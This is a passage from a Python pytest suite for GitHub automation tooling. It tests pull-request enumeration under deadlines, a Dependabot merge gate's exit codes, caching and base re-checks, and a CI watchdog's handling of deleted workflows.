def _stub_enumeration(monkeypatch, repos, rows, total=None):
    """rows: {repo: list-of-PR-dicts | None (GitHub did not answer)}"""
    monkeypatch.setattr(cp, "all_repos", lambda: list(repos))
    monkeypatch.setattr(cp, "gh_json",
                        lambda *args: rows.get(args[args.index("--repo") + 1]))
    monkeypatch.setattr(cp, "_search_total",
                        (lambda q: total) if total is not None else
                        (lambda q: pytest.fail("oracle asked on an incomplete walk")))
    monkeypatch.setattr(cp, "OWNERS", ["o"])


def _row(num, login="app/dependabot"):
    return {"number": num, "title": "t", "body": "", "labels": [],
            "author": {"login": login, "is_bot": True}}


def test_no_deadline_lists_every_repo(monkeypatch):
    repos = [f"o/r{i}" for i in range(5)]
    _stub_enumeration(monkeypatch, repos, {r: [_row(1)] for r in repos}, total=5)
    e = cp.enumerate_open_prs(workers=3)
    assert e.complete and len(e.prs) == 5 and e.unreached == []
    # Repo order is the queue order, whatever order the threads finished in.
    assert [p["repository"]["nameWithOwner"] for p in e.prs] == repos


def test_an_expired_deadline_lists_nothing_and_says_so(monkeypatch):
    repos = [f"o/r{i}" for i in range(4)]
    _stub_enumeration(monkeypatch, repos, {r: [_row(1)] for r in repos})
    e = cp.enumerate_open_prs(deadline=0, clock=lambda: 100, workers=1)
    assert e.stopped_early and not e.complete
    assert len(e.unreached) + len(e.listed) == 4
    # Whatever finished before the deadline is kept; nothing is invented.
    assert len(e.prs) == len(e.listed)


def test_a_deadline_mid_walk_keeps_the_repos_it_reached(monkeypatch):
    repos = [f"o/r{i}" for i in range(6)]
    _stub_enumeration(monkeypatch, repos, {r: [_row(1)] for r in repos})
    ticks = iter([0, 0, 0, 99, 99, 99])
    # One worker, so repos are listed strictly in order and the count is exact.
    e = cp.enumerate_open_prs(deadline=10, clock=lambda: next(ticks), workers=1)
    assert e.stopped_early
    assert e.listed[:3] == repos[:3] and len(e.prs) >= 3
    assert set(e.unreached) <= set(repos[3:])
    assert len(e.listed) + len(e.unreached) == 6


def test_a_repo_github_would_not_list_is_unlisted_not_empty(monkeypatch):
    """None from gh is "did not answer", and used to be rendered as "no PRs
    in this repo" -- the absence of an answer printed as one (§22)."""
    repos = ["o/a", "o/b", "o/c"]
    _stub_enumeration(monkeypatch, repos, {"o/a": [_row(1)], "o/b": None, "o/c": []})
    e = cp.enumerate_open_prs(workers=2)
    assert e.unlisted == ["o/b"] and e.listed == ["o/a", "o/c"]
    assert not e.complete                     # and so the oracle is not asked
    assert len(e.prs) == 1


def test_fetch_open_prs_warns_about_unlisted_repos(monkeypatch, capsys):
    _stub_enumeration(monkeypatch, ["o/a", "o/b"], {"o/a": [_row(1)], "o/b": None})
    prs = cp.fetch_open_prs(workers=2)
    assert len(prs) == 1
    assert "o/b" in capsys.readouterr().err


def test_the_search_oracle_still_catches_an_overcount(monkeypatch):
    repos = ["o/a", "o/b"]
    _stub_enumeration(monkeypatch, repos, {r: [_row(1), _row(2)] for r in repos}, total=1)
    with pytest.raises(RuntimeError, match="enumeration is wrong"):
        cp.enumerate_open_prs(workers=2)


def test_a_repo_at_the_per_repo_limit_still_refuses(monkeypatch):
    _stub_enumeration(monkeypatch, ["o/a"], {"o/a": [_row(i) for i in range(300)]}, total=300)
    with pytest.raises(RuntimeError, match="per-repo PR limit"):
        cp.enumerate_open_prs(workers=1)


def test_workers_come_from_the_environment():
    assert cp._workers_from_env() >= 1
    import os as _os
    saved = _os.environ.get("GATE_WORKERS")
    try:
        _os.environ["GATE_WORKERS"] = "3"
        assert cp._workers_from_env() == 3
        _os.environ["GATE_WORKERS"] = "0"
        assert cp._workers_from_env() == 1          # never zero threads
        _os.environ["GATE_WORKERS"] = "lots"
        assert cp._workers_from_env() == 8
    finally:
        if saved is None:
            _os.environ.pop("GATE_WORKERS", None)
        else:
            _os.environ["GATE_WORKERS"] = saved


# --------------------------------------------------------------------------
# the exit status
#
# A sweep that judged nothing must not exit like one that judged everything.
# The scheduler reads the status, not the prose: on 2026-10-06 the task
# showed green over a run that printed STOPPED AT BUDGET with 109 PRs
# unreached and zero rows.


def _run_main(monkeypatch, sweep):
    monkeypatch.setattr(mg, "sweep", lambda deadline=None: sweep)
    monkeypatch.setattr(mg, "DRY_RUN", True)
    return mg.main()


def test_a_sweep_that_judged_nothing_at_the_budget_exits_nonzero(monkeypatch, capsys):
    s = mg.Sweep()
    s.stopped_early, s.unreached = True, 109
    assert _run_main(monkeypatch, s) == mg.EXIT_NO_VERDICTS
    assert mg.EXIT_NO_VERDICTS not in (0, 1)       # 1 is ci_watchdog's blocker
    assert "did not happen" in capsys.readouterr().out


def test_a_sweep_that_reached_some_verdicts_at_the_budget_exits_zero(monkeypatch):
    s = mg.Sweep()
    s.stopped_early, s.unreached = True, 15
    s.review.append(("o/a", 1, "shape=mixed", "t"))
    assert _run_main(monkeypatch, s) == 0


def test_a_complete_sweep_with_nothing_to_judge_exits_zero(monkeypatch):
    # An empty queue is a real, complete answer, not a failed run.
    assert _run_main(monkeypatch, mg.Sweep()) == 0


def test_no_verdict_rows_alone_do_not_count_as_verdicts(monkeypatch):
    # `failed` is the absence of a verdict. Stopped at budget with only
    # those is still a sweep that decided nothing.
    s = mg.Sweep()
    s.stopped_early, s.unreached = True, 3
    s.failed.append(("o/a", 1, "GitHub did not answer", "t"))
    assert _run_main(monkeypatch, s) == mg.EXIT_NO_VERDICTS


# --------------------------------------------------------------------------
# per-repo reads are cached within a sweep
#
# allow_auto_merge, the required checks on a base, and that base's head are
# facts about the repo. They were re-read for every PR in it: twenty
# Dependabot PRs cost sixty reads for three answers, and the sweep ran out
# of budget before it ran out of queue.


def _counting_gh(answers):
    calls = []
    fake = _gh(answers)

    def counting(*args):
        calls.append(" ".join(args))
        return fake(*args)
    return counting, calls


def test_repo_level_reads_happen_once_per_repo_per_sweep(monkeypatch):
    sh, calls = _counting_gh(_green_repo("base0"))
    monkeypatch.setattr(mg, "sh_strict", sh)
    monkeypatch.setattr(mg, "changed_paths", lambda *a: ["uv.lock"])
    monkeypatch.setattr(mg, "request_rebase", lambda *a: "")
    s, cache = mg.Sweep(), mg.RepoCache(NO_DIFF_REVIEW)
    for n in (7, 7, 7):
        mg._evaluate(_bot_pr(n), "o/r", n, {}, s, cache)
    per_repo = [c for c in calls if ".allow_auto_merge" in c
                or "required_status_checks" in c or "branches/main" in c]
    assert len(per_repo) == 3           # one each, not one each per PR
    assert sum("--jq .head.sha" in c for c in calls) == 3  # per-PR reads stay per PR


def test_a_failed_repo_read_is_not_cached(monkeypatch):
    """One blip must not become a repo's worth of NO VERDICT rows."""
    attempts = []

    def flaky():
        attempts.append(1)
        if len(attempts) == 1:
            raise mg.ReadFailed("tls blip")
        return True

    cache = mg.RepoCache(NO_DIFF_REVIEW)
    with pytest.raises(mg.ReadFailed):
        cache.get(("allow_auto_merge", "o/r"), flaky)
    assert cache.get(("allow_auto_merge", "o/r"), flaky) is True
    assert cache.get(("allow_auto_merge", "o/r"), flaky) is True
    assert len(attempts) == 2


def test_the_cache_reads_a_key_once_across_threads():
    import threading as _threading
    from concurrent.futures import ThreadPoolExecutor as _Pool
    reads = []
    gate = _threading.Event()

    def read():
        reads.append(_threading.get_ident())
        gate.wait(1)
        return "v"

    cache = mg.RepoCache(NO_DIFF_REVIEW)
    with _Pool(max_workers=8) as pool:
        futs = [pool.submit(cache.get, ("k",), read) for _ in range(8)]
        gate.set()
        assert {f.result() for f in futs} == {"v"}
    assert len(reads) == 1


# --------------------------------------------------------------------------
# the base is re-read at the moment of the write
#
# Caching the branch head widens the window between "base read" and "merge"
# from seconds to a whole sweep. §29 is a rule about the base at the moment
# of the WRITE, so a real merge re-reads it once, uncached, right before.


def _green_then_moved(moved_to):
    """Cached read says base0 (fresh); the uncached re-read says the base has moved."""
    seen = {"branches": 0}

    def fake(*args):
        joined = " ".join(args)
        if "branches/main --jq .commit.sha" in joined:
            seen["branches"] += 1
            return "base0" if seen["branches"] == 1 else moved_to
        return _gh(_green_repo("base0"))(*args)
    return fake, seen


def test_a_real_merge_rechecks_the_base_uncached_first(monkeypatch):
    fake, seen = _green_then_moved("base1")
    monkeypatch.setattr(mg, "sh_strict", fake)
    monkeypatch.setattr(mg, "changed_paths", lambda *a: ["uv.lock"])
    monkeypatch.setattr(mg, "request_rebase", lambda *a: " — would request dependabot rebase")
    monkeypatch.setattr(mg, "DRY_RUN", False)
    merges = []
    monkeypatch.setattr(mg, "sh", lambda *a: merges.append(a) or (0, "", ""))
    s = mg.Sweep()
    mg._evaluate(_bot_pr(7), "o/r", 7, {}, s, mg.RepoCache(NO_DIFF_REVIEW))
    assert merges == []                        # nothing merged
    assert s.armed == [] and len(s.stale) == 1
    assert "base1" in s.stale[0][2]
    assert seen["branches"] == 2               # cached read + the pre-write one


def test_a_dry_run_does_not_pay_for_the_recheck(monkeypatch):
    fake, seen = _green_then_moved("base1")
    monkeypatch.setattr(mg, "sh_strict", fake)
    monkeypatch.setattr(mg, "changed_paths", lambda *a: ["uv.lock"])
    monkeypatch.setattr(mg, "DRY_RUN", True)
    s = mg.Sweep()
    mg._evaluate(_bot_pr(7), "o/r", 7, {}, s, mg.RepoCache(NO_DIFF_REVIEW))
    assert len(s.armed) == 1 and seen["branches"] == 1


# --------------------------------------------------------------------------
# writes are serial, on the sweep's own thread, after all of a PR's reads


def test_writes_happen_on_the_calling_thread_never_in_a_reader(monkeypatch):
    """Reads fan out; every write -- disarm, merge, label, rebase comment --
    goes through sh() in _decide(), which the sweep runs itself."""
    import threading as _threading
    main_thread = _threading.get_ident()
    threads = []

    monkeypatch.setattr(mg, "sh_strict", _gh(_green_repo("base0")))
    monkeypatch.setattr(mg, "changed_paths", lambda *a: ["uv.lock"])
    monkeypatch.setattr(mg, "request_rebase", lambda *a: "")
    monkeypatch.setattr(mg, "DRY_RUN", False)
    monkeypatch.setattr(mg, "sh", lambda *a: threads.append(_threading.get_ident()) or (0, "", ""))
    monkeypatch.setattr(mg, "load_data_dirs", lambda: {})
    monkeypatch.setattr(mg, "load_gate_config", lambda: NO_DIFF_REVIEW)
    monkeypatch.setattr(mg, "is_loop_produced", lambda repo, num, pr: True)
    # The same green PR three times over: _green_repo() answers for #7.
    prs = [dict(_bot_pr(7), repository={"nameWithOwner": "o/r"}) for _ in range(3)]
    monkeypatch.setattr(mg, "enumerate_open_prs",
                        lambda deadline=None, clock=None, workers=None: _enum(prs))

    s = mg.sweep(workers=3)
    assert threads and set(threads) == {main_thread}
    # One merge per base per sweep, with reads having run in parallel: the
    # first green PR merges, the other two are stale by `moved`.
    assert len(s.armed) == 1 and len(s.stale) == 2
    assert all("moved earlier this sweep" in why for _, _, why, _ in s.stale)


# --------------------------------------------------------------------------
# the watchdog's Budget
#
# Same reasoning as sweep()'s: a watchdog killed by its supervisor makes a
# fleet look unwatched and healthy for identical reasons. It timed out daily
# for two days that way.



def _stub_scan(monkeypatch, verdicts):
    """verdicts: {repo: (severity, why)}"""
    monkeypatch.setattr(cw, "verdict", lambda r: verdicts[r])


def test_no_budget_scans_every_repo(monkeypatch):
    repos = [f"o/r{i}" for i in range(4)]
    _stub_scan(monkeypatch, {r: (None, "") for r in repos})
    flagged, healthy, no_ci, unreached = cw.scan(repos)
    assert healthy == 4 and unreached == 0


def test_an_expired_budget_scans_nothing_and_says_so(monkeypatch):
    repos = [f"o/r{i}" for i in range(4)]
    _stub_scan(monkeypatch, {r: (None, "") for r in repos})
    flagged, healthy, no_ci, unreached = cw.scan(repos, deadline=0,
                                                 clock=lambda: 100)
    assert healthy == 0 and unreached == 4


def test_a_partial_scan_keeps_what_it_judged(monkeypatch):
    repos = [f"o/r{i}" for i in range(4)]
    _stub_scan(monkeypatch, {r: ("BROKEN", "red") for r in repos})
    ticks = iter([0, 0, 99, 99])
    flagged, healthy, no_ci, unreached = cw.scan(repos, deadline=10,
                                                 clock=lambda: next(ticks))
    assert len(flagged) == 2 and unreached == 2


def test_a_repo_is_judged_whole_or_not_at_all(monkeypatch):
    seen = []

    def verdict(r):
        seen.append(r)
        return (None, "")

    monkeypatch.setattr(cw, "verdict", verdict)
    repos = [f"o/r{i}" for i in range(3)]
    ticks = iter([0, 99, 99])
    _, _, _, unreached = cw.scan(repos, deadline=10, clock=lambda: next(ticks))
    assert seen == ["o/r0"] and unreached == 2


def test_an_unread_repo_is_not_an_unreached_one(monkeypatch):
    """`?` means a verdict was attempted and GitHub did not answer.
    `unreached` means it was never attempted."""
    def verdict(r):
        raise cw.ReadFailed("GitHub did not answer")

    monkeypatch.setattr(cw, "verdict", verdict)
    repos = [f"o/r{i}" for i in range(3)]
    ticks = iter([0, 0, 99])
    flagged, _, _, unreached = cw.scan(repos, deadline=10,
                                       clock=lambda: next(ticks))
    assert [f[0] for f in flagged] == ["?", "?"] and unreached == 1


# --------------------------------------------------------------------------
# a deleted workflow is history, not health
#
# finance-owl deleted "Deploy Production" on 2026-09-10; its last runs, all
# red, stayed inside the 100-run window and the watchdog headlined the repo
# BROKEN for four days over a workflow that no longer existed.

def _stub_repo(monkeypatch, runs, live, red=(None, 0, "")):
    monkeypatch.setattr(cw, "default_branch", lambda r: "main")
    monkeypatch.setattr(cw, "default_branch_runs", lambda r, b, limit=100: runs)
    monkeypatch.setattr(cw, "live_workflows", lambda r, b: live)
    monkeypatch.setattr(cw, "required_red", lambda r, b: red)


def _run(name, conclusion, days_ago=0):
    at = (cw.NOW - dt.timedelta(days=days_ago)).strftime("%Y-%m-%dT%H:%M:%SZ")
    return {"name": name, "conclusion": conclusion, "at": at}


def test_a_deleted_workflows_red_runs_do_not_count(monkeypatch):
    runs = [_run("CI", "success"), _run("Deploy Production", "failure", 1),
            _run("Deploy Production", "failure", 3)]
    _stub_repo(monkeypatch, runs, live={"CI"})
    sev, why = cw.verdict("o/r")
    assert sev is None and why.startswith("green")


def test_a_live_workflows_red_runs_still_count(monkeypatch):
    runs = [_run("CI", "success"), _run("Deploy Production", "failure", 1),
            _run("Deploy Production", "failure", 3)]
    _stub_repo(monkeypatch, runs, live={"CI", "Deploy Production"},
               red=(["x"], 1, "PR #1"))
    sev, why = cw.verdict("o/r")
    assert sev == "BROKEN" and "Deploy Production" in why


def test_an_unreadable_workflow_list_keeps_every_run(monkeypatch):
    runs = [_run("CI", "success"), _run("Deploy Production", "failure", 1)]
    _stub_repo(monkeypatch, runs, live=None, red=(["x"], 1, "PR #1"))
    sev, _ = cw.verdict("o/r")
    assert sev == "BROKEN"


def test_only_deleted_workflows_reads_as_no_ci(monkeypatch):
    _stub_repo(monkeypatch, [_run("Old", "failure")], live=set())
    assert cw.verdict("o/r")[0] == "NOCI"


def _stub_gh(monkeypatch, answers):
    """answers: {substring of the api path: (returncode, stdout[, stderr])}"""
    class R:
        def __init__(self, rc, out, err=""):
            self.returncode, self.stdout, self.stderr = rc, out, err

    def run(cmd):
        path = cmd[2]
        for key, answer in answers.items():
            if key in path:
                return R(*answer)
        raise AssertionError(f"unexpected gh call {path}")
    monkeypatch.setattr(cw, "_run_gh", run)


def test_a_registered_workflow_with_no_file_is_not_live(monkeypatch):
    """GitHub keeps a deleted workflow `active` forever; the file decides."""
    _stub_gh(monkeypatch, {
        "actions/workflows": (0, json.dumps([
            {"name": "CI", "path": ".github/workflows/ci.yml"},
            {"name": "org-osv", "path": ".github/workflows/org-osv.yml"},
            {"name": "Dependabot Updates", "path": "dynamic/dependabot/dependabot-updates"},
        ])),
        "contents/.github/workflows": (0, json.dumps(["ci.yml"])),
    })
    assert cw.live_workflows("o/r", "main") == {"CI"}


def test_an_empty_workflow_directory_means_nothing_is_live(monkeypatch):
    _stub_gh(monkeypatch, {
        "actions/workflows": (0, json.dumps([{"name": "Old", "path": ".github/workflows/old.yml"}])),
        "contents/.github/workflows": (1, "", "gh: Not Found (HTTP 404)"),   # directory gone
    })
    assert cw.live_workflows("o/r", "main") == set()


def test_a_file_listing_that_failed_for_any_other_reason_is_not_empty(monkeypatch):
    """Only a 404 means "no files". A blip -- or a transport refusing a jq
    form it cannot model -- used to read as an empty directory, which
    filtered out every workflow and filed every repo as NOCI in REST mode."""
    _stub_gh(monkeypatch, {
        "actions/workflows": (0, json.dumps([{"name": "CI", "path": ".github/workflows/ci.yml"}])),
        "contents/.github/workflows": (1, "", "gh-transport: unsupported jq expression"),
    })
    assert cw.live_workflows("o/r", "main") is None     # keep every run


def test_an_unreadable_workflow_list_is_none(monkeypatch):
    _stub_gh(monkeypatch, {"actions/workflows": (1, ""), "contents": (0, "[]")})
    assert cw.live_workflows("o/r", "main") is None
